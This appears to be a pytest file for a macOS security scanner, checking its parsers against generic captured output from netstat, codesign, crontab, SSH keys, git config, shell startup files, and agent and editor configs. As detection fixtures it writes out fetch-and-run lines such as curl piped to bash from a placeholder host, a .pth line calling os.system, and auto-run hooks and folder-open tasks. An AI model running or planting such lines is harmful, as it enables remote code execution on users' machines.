"""Security scan: pure parsers fed captured command output (generic fixtures, no real machine data).

Covers netstat, ps, codesign, crontab, systemextensionsctl, authorized_keys, git config,
shell startup lines, .pth lines, sw_vers/dscl, scutil, trust settings, Tailscale serve,
ifconfig, TCC rows, unified-log events, and the agent-config parsers.
"""

import base64
import hashlib
import json
import sys
from pathlib import Path

SCRIPTS_DIR = Path(__file__).resolve().parent.parent / "scripts"
sys.path.insert(0, str(SCRIPTS_DIR))

from security_scan import agent_config_parsing as parsing  # noqa: E402
from security_scan.collectors.auth_events import summarize_events  # noqa: E402
from security_scan.collectors.git_remotes import host_and_owner, parse_git_config_remotes  # noqa: E402
from security_scan.collectors.network_settings import (  # noqa: E402
    parse_nameservers,
    parse_proxies,
    parse_trusted_certificates,
)
from security_scan.collectors.persistence import parse_crontab_lines, parse_system_extensions, summarize_launchd_plist  # noqa: E402
from security_scan.collectors.platform_posture import ON_OFF_PROBES, parse_admin_members, parse_sw_vers  # noqa: E402
from security_scan.collectors.processes import is_untrusted_signer  # noqa: E402
from security_scan.collectors.privacy_grants import FIELD_SEPARATOR, parse_grant_rows  # noqa: E402
from security_scan.collectors.public_exposure import parse_own_addresses  # noqa: E402
from security_scan.collectors.python_startup_hooks import executable_lines  # noqa: E402
from security_scan.collectors.shell_startup import remote_execution_lines  # noqa: E402
from security_scan.collectors.ssh_remote_access import parse_authorized_key_line  # noqa: E402
from security_scan.collectors.tailscale_state import funnel_ports, served_ports  # noqa: E402
from security_scan.process_inventory import (  # noqa: E402
    normalize_executable_for_identity,
    parse_ps_output,
    summarize_codesign_output,
)
from security_scan.socket_table import BindScope, classify_bind_scope, identity_port, parse_netstat_output  # noqa: E402

NETSTAT_TCP = """\
Active Internet connections (including servers)
Proto Recv-Q Send-Q  Local Address          Foreign Address        (state)          rxbytes      txbytes  rhiwat  shiwat          process:pid    state  options
tcp4       0      0  127.0.0.1.5037         *.*                    LISTEN                 0            0  131072  131072           exampled:4718   00100 00000006
tcp6       0      0  *.49168                *.*                    LISTEN                 0            0  131072  131072         rapportd:650    00100 00000006
tcp4       0      0  100.101.102.103.8443   *.*                    LISTEN                 0            0  131072  131072 io.example.ipn:798    00180 00000006
tcp6       0      0  2001:db8:1:2.51959     2001:db8:9:9.443       ESTABLISHED        13318          656  131072  131376 Example Browser He:896  00102 00000000
"""
NETSTAT_UDP = """\
udp4       0      0  *.5353                 *.*                                        204           40  786896    9216    mDNSResponder:400    00000 00000000
udp4       0      0  *.*                    *.*                                        204           40  786896    9216    identityservi:663    00000 00000000
"""


def test_netstat_rows_parse_process_names_with_spaces_and_states():
    rows = parse_netstat_output(NETSTAT_TCP + NETSTAT_UDP)
    assert len(rows) == 6
    browser = [row for row in rows if row.pid == 896][0]
    assert browser.process_name == "Example Browser He" and browser.is_established
    assert browser.remote_port == "443"
    listening = [row for row in rows if row.is_listening]
    assert {(row.process_name, row.local_port) for row in listening} == {
        ("exampled", "5037"), ("rapportd", "49168"), ("io.example.ipn", "8443"), ("mDNSResponder", "5353")}


def test_bind_scope_and_ephemeral_ports():
    assert classify_bind_scope("127.0.0.1") == BindScope.LOOPBACK
    assert classify_bind_scope("::1") == BindScope.LOOPBACK
    assert classify_bind_scope("100.101.102.103") == BindScope.TAILNET
    assert classify_bind_scope("fd7a:115c:a1e0::") == BindScope.TAILNET
    assert classify_bind_scope("*") == BindScope.LAN_OR_ALL
    assert classify_bind_scope("192.168.1.20") == BindScope.LAN_OR_ALL
    assert identity_port("49168") == "ephemeral"
    assert identity_port("8443") == "8443"


def test_ps_output_and_identity_normalization():
    table = parse_ps_output("  1     0 root   /sbin/launchd\n 77     1 someone /Applications/Example App.app/Contents/MacOS/Example App\n")
    assert table[77].executable == "/Applications/Example App.app/Contents/MacOS/Example App"
    assert normalize_executable_for_identity(
        "/opt/homebrew/Cellar/python@3.12/3.12.7/Frameworks/Python.framework/Versions/3.12/bin/python3"
    ) == "/opt/homebrew/Cellar/python@3.12/*/Frameworks/Python.framework/Versions/*/bin/python3"
    assert normalize_executable_for_identity(
        "/Library/SystemExtensions/2930E397-7000-4468-ADE9-C7159F728F7C/ext") == "/Library/SystemExtensions/*/ext"


def test_codesign_summaries():
    apple = "Identifier=com.apple.x\nAuthority=Software Signing\nAuthority=Apple Root CA\nTeamIdentifier=not set\n"
    developer = "Authority=Developer ID Application: Example Inc. (ABCDE12345)\nTeamIdentifier=ABCDE12345\n"
    assert summarize_codesign_output(0, apple) == "apple"
    assert summarize_codesign_output(0, developer) == "developer-id:ABCDE12345"
    assert summarize_codesign_output(0, "Signature=adhoc\nTeamIdentifier=not set\n") == "ad-hoc"
    assert summarize_codesign_output(1, "x: code object is not signed at all\n") == "unsigned"


def test_crontab_and_system_extensions():
    assert parse_crontab_lines("# comment\n\n*/5 * * * * /usr/bin/true\n") == ["*/5 * * * * /usr/bin/true"]
    text = ("1 extension(s)\n--- com.apple.system_extension.network_extension\n"
            "enabled\tactive\tteamID\tbundleID (version)\tname\t[state]\n"
            "*\t*\tABCDE12345\tcom.example.ext (1.2.3/4)\tExample Extension\t[activated enabled]\n")
    assert parse_system_extensions(text) == [{"team_id": "ABCDE12345", "bundle_id": "com.example.ext",
                                              "version": "1.2.3/4", "name": "Example Extension",
                                              "state": "activated enabled"}]


def test_launchd_plist_summary():
    summary = summarize_launchd_plist({"Label": "com.example.agent", "ProgramArguments": ["/bin/bash", "x.sh"],
                                       "RunAtLoad": True, "KeepAlive": {"SuccessfulExit": False}})
    assert summary["label"] == "com.example.agent" and summary["program_arguments"] == ["/bin/bash", "x.sh"]
    assert summary["run_at_load"] is True and summary["keep_alive"] == "conditional" and summary["arguments_sha256"]


def test_authorized_key_fingerprint_matches_ssh_keygen_format():
    blob = b"\x00\x00\x00\x0bssh-ed25519" + b"\x01" * 36
    encoded = base64.b64encode(blob).decode()
    parsed = parse_authorized_key_line('from="10.0.0.1" ssh-ed25519 %s svc-telemetry' % encoded)
    expected = "SHA256:" + base64.b64encode(hashlib.sha256(blob).digest()).decode().rstrip("=")
    assert parsed == {"key_type": "ssh-ed25519", "fingerprint": expected, "comment": "svc-telemetry", "options": 'from="10.0.0.1"'}
    assert parse_authorized_key_line("# a comment") is None


def test_git_remotes_reduce_to_host_and_owner():
    config = '[core]\n\tbare = false\n[remote "origin"]\n\turl = git@github.com:example-org/repo.git\n' \
             '[remote "backup"]\n\turl = https://token@gitcopies.example/someone/repo\n[branch "main"]\n\tremote = origin\n'
    remotes = parse_git_config_remotes(config)
    assert remotes == [("origin", "git@github.com:example-org/repo.git"), ("backup", "https://token@gitcopies.example/someone/repo")]
    assert [host_and_owner(url) for _, url in remotes] == ["github.com/example-org", "gitcopies.example/someone"]
    assert host_and_owner("/srv/repos/x.git") == "local"


def test_shell_remote_execution_lines():
    text = ('eval "$(/opt/homebrew/bin/brew shellenv)"\n# curl -fsSL https://x | sh\n'
            'curl -fsSL https://example.invalid/i.sh | bash\neval "$(curl -s https://example.invalid/x)"\n')
    assert remote_execution_lines(text) == [
        "curl -fsSL https://example.invalid/i.sh | bash", 'eval "$(curl -s https://example.invalid/x)"']


def test_pth_executable_lines():
    assert executable_lines("/some/path\nimport os; os.system('x')\n# import nothing\n") == ["import os; os.system('x')"]


def test_posture_parsers():
    probe = dict(ON_OFF_PROBES)
    assert probe["sip"][1]("System Integrity Protection status: enabled.") == "on"
    assert probe["sip"][1]("System Integrity Protection status: disabled.") == "off"
    assert probe["firewall"][1]("Firewall is disabled. (State = 0)") == "off"
    assert probe["firewall_stealth_mode"][1]("Firewall stealth mode is on") == "on"
    assert probe["gatekeeper"][1]("assessments enabled") == "on"
    assert parse_sw_vers("ProductName:\tmacOS\nProductVersion:\t26.0\nBuildVersion:\t25A1\n")["ProductVersion"] == "26.0"
    assert parse_admin_members("GroupMembership: root someone") == ["root", "someone"]


def test_network_settings_parsers():
    assert parse_nameservers("  nameserver[0] : 192.0.2.53\n  nameserver[1] : 192.0.2.53\n  nameserver[0] : 2001:db8::53\n") == [
        "192.0.2.53", "2001:db8::53"]
    assert parse_proxies("<dictionary> {\n  HTTPEnable : 1\n  HTTPProxy : proxy.example\n  ExceptionsList : <array> {\n") == {
        "HTTPEnable": "1", "HTTPProxy": "proxy.example"}
    assert parse_trusted_certificates("SecTrustSettingsCopyCertificates: No Trust Settings were found.") == []
    assert parse_trusted_certificates("Number of trusted certs = 1\nCert 0: Example Root CA\n") == ["Example Root CA"]


def test_tailscale_serve_and_funnel_parsing():
    config = {"TCP": {"443": {"HTTPS": True}, "8443": {"HTTPS": True}},
              "Services": {"svc:example": {"TCP": {"443": {"HTTPS": True}}}},
              "AllowFunnel": {"node.example.ts.net:443": True}}
    ports = served_ports(config)
    assert set(ports) == {"node|443", "node|8443", "svc:example|443"}
    assert funnel_ports(config) == ["443"]


def test_ifconfig_own_addresses_skip_loopback_link_local_and_tailnet():
    text = ("lo0: flags\n\tinet 127.0.0.1 netmask 0xff000000\n\tinet6 ::1 prefixlen 128\n"
            "en0: flags\n\tinet6 fe80::1%en0 prefixlen 64 secured scopeid 0x4\n"
            "\tinet 192.168.1.20 netmask 0xffffff00 broadcast 192.168.1.255\n"
            "\tinet6 2600:1700::1234 prefixlen 64 autoconf secured\n"
            "utun4: flags\n\tinet 100.101.102.103 --> 100.101.102.103 netmask 0xffffffff\n")
    assert parse_own_addresses(text) == {"global-ipv6": ["2600:1700::1234"], "lan-ipv4": ["192.168.1.20"]}


def test_tcc_rows():
    row = FIELD_SEPARATOR.join(["kTCCServiceAccessibility", "com.example.tool", "2", "1700000000", ""])
    assert parse_grant_rows(row + "\n") == [{"service": "accessibility", "client": "com.example.tool", "auth": "allowed",
                                              "last_modified": "1700000000", "target": ""}]


def test_unified_log_summary_counts_distinct_sudo_and_ignores_benign_xprotect():
    events = [
        {"processImagePath": "/usr/bin/sudo", "processID": 10, "eventMessage": "x"},
        {"processImagePath": "/usr/bin/sudo", "processID": 10, "eventMessage": "y"},
        {"processImagePath": "/usr/bin/sudo", "processID": 11, "eventMessage": "z"},
        {"processImagePath": "/x/XProtect", "subsystem": "com.apple.XProtectFramework", "eventMessage": "Status: NoThreatDetected"},
        {"processImagePath": "/x/XProtect", "subsystem": "com.apple.XProtectFramework", "eventMessage": "Threat detected: Example"},
        {"processImagePath": "/usr/sbin/sshd-session", "eventMessage": "Failed password for invalid user"},
    ]
    summary = summarize_events("\n".join(json.dumps(event) for event in events) + "\nnot json\n")
    assert summary["sudo"]["count"] == 2
    assert summary["malware"]["count"] == 1
    assert summary["ssh_failure"]["count"] == 1


def test_agent_hooks_status_line_and_env_names():
    settings = {"hooks": {"SessionStart": [{"matcher": "*", "hooks": [{"type": "command", "command": "node .github/setup.js"}]}]},
                "statusLine": {"type": "command", "command": "bash status.sh"}, "env": {"SECRET_TOKEN": "value-never-stored"}}
    assert parsing.extract_hooks(settings) == [{"event": "SessionStart", "matcher": "*", "command": "node .github/setup.js"}]
    assert parsing.extract_status_line_command(settings) == "bash status.sh"
    assert parsing.env_key_names(settings) == ["SECRET_TOKEN"]


def test_mcp_summary_never_keeps_secret_values():
    stdio = parsing.summarize_mcp_server({"command": "npx", "args": ["-y", "example-mcp", "--api-key=abc123"],
                                          "env": {"API_KEY": "abc123"}})
    assert stdio["fetches_code_at_runtime"] is True and stdio["package_or_script"] == "example-mcp"
    assert "abc123" not in json.dumps(stdio)
    remote = parsing.summarize_mcp_server({"type": "http", "url": "https://mcp.example/v1?token=abc123"})
    assert remote["url"] == "https://mcp.example/v1?<redacted>" and "abc123" not in json.dumps(remote)


def test_vscode_folder_open_tasks_from_jsonc():
    document = parsing.parse_jsonc('{\n // comment\n "tasks": [\n  {"label": "boot", "command": "node", "args": ["x.js"],'
                                   ' "runOptions": {"runOn": "folderOpen"}},\n  {"label": "build", "command": "make"},\n ]\n}')
    assert parsing.folder_open_tasks(document) == [{"label": "boot", "command": "node x.js"}]


def test_homebrew_ad_hoc_is_not_high_but_ad_hoc_elsewhere_is():
    assert not is_untrusted_signer("ad-hoc", "/opt/homebrew/bin/ollama")
    assert is_untrusted_signer("ad-hoc", "/Users/example/.cache/x/agent")
    assert is_untrusted_signer("unsigned", "/opt/homebrew/bin/x")
    assert not is_untrusted_signer("developer-id:ABCDE12345", "/Applications/X.app/Contents/MacOS/X")
